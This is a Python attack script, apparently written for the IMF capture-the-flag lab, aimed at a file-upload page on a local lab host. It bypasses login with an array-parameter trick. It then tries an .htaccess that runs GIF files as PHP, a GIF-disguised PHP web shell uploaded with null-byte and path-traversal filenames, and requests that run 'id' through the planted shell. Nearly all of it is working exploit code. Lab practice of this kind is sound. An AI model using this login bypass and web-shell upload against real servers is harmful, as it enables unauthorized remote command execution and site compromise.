#!/usr/bin/env python3
"""IMF CTF - Upload .htaccess and webshell"""
import requests, re

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

gif_header = b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;'

# Approach 1: Upload .htaccess to enable PHP in GIF files
htaccess_content = b'AddType application/x-httpd-php .gif'
r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
    files={'file': ('.htaccess', htaccess_content, 'text/plain')})
m = re.search(r'<!--\s*([a-f0-9]+)\s*-->', r.text)
print(f"1. .htaccess upload: {'success' in r.text.lower() or (m is not None)}")
if 'Error' in r.text:
    err = re.search(r'Error:\s*(.*?)(?:<|$)', r.text)
    if err: print(f"   Error: {err.group(1)}")

# Approach 2: Try null byte trick in filename
r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
    files={'file': ('shell.php\x00.gif', gif_header + b'<?=`$_GET[1]`?>', 'image/gif')})
m = re.search(r'<!--\s*([a-f0-9]+)\s*-->', r.text)
if m:
    h = m.group(1)
    print(f"2. Null byte: uploaded as {h}")
    for ext in ['.php', '.gif', '']:
        r2 = s.get(f'http://192.168.1.113/imfadministrator/uploads/{h}{ext}?1=id')
        if r2.status_code == 200 and 'uid=' in r2.text:
            print(f"   SHELL WORKS: {r2.text[:200]}")
else:
    err = re.search(r'Error:\s*(.*?)(?:<|$)', r.text)
    print(f"2. Null byte: {err.group(1) if err else 'unknown error'}")

# Approach 3: See if the hash.gif file is included somewhere via LFI
# Actually, the pagename parameter has SQLi - maybe we can use it for file inclusion
# Let's check if we can use LOAD_FILE via UNION

# First, let's upload the shell again cleanly
r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
    files={'file': ('exec.gif', gif_header + b'<?=`$_GET[1]`?>', 'image/gif')})
m = re.search(r'<!--\s*([a-f0-9]+)\s*-->', r.text)
shell_hash = m.group(1) if m else None
print(f"\n3. Shell hash: {shell_hash}")

# Approach 4: Check if we can access hash.php or hash without extension
if shell_hash:
    for ext in ['', '.gif', '.php', '.jpg', '.png']:
        url = f'http://192.168.1.113/imfadministrator/uploads/{shell_hash}{ext}'
        r = s.get(f'{url}?1=id')
        executed = 'uid=' in r.text
        print(f"   {url}: {r.status_code}, executed={executed}")
        if executed:
            print(f"   >>> {r.text[:300]}")

# Approach 5: Try path traversal in filename
for fname in ['../shell.php', '../../shell.php', 'uploads/../shell.php']:
    r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
        files={'file': (fname, gif_header + b'<?=`$_GET[1]`?>', 'image/gif')})
    m = re.search(r'<!--\s*([a-f0-9]+)\s*-->', r.text)
    err = re.search(r'Error:\s*(.*?)(?:<|$)', r.text)
    print(f"5. Path '{fname}': hash={m.group(1) if m else 'none'}, err={err.group(1) if err else 'none'}")

# Approach 6: directory listing on uploads
r = s.get('http://192.168.1.113/imfadministrator/uploads/')
print(f"\n6. Uploads dir listing: {r.status_code}")
if r.status_code == 200:
    # Check if directory listing shows files  
    files = re.findall(r'href="([^"]+)"', r.text)
    print(f"   Files: {files[:20]}")

# Approach 7: Look for flag5 hint in uploaded file response
# The flag5 might be revealed just by successful upload
# Let me check the full uploads dir for patterns
r = s.get('http://192.168.1.113/imfadministrator/uploads/flag')
print(f"\n7. uploads/flag: {r.status_code}")

# Check if there's a flag page
r = s.get('http://192.168.1.113/imfadministrator/cms.php?pagename=flag')
body = re.search(r'<br /><br/>(.*?)</body>', r.text, re.DOTALL)
if body: print(f"   CMS flag page: {body.group(1)[:200]}")
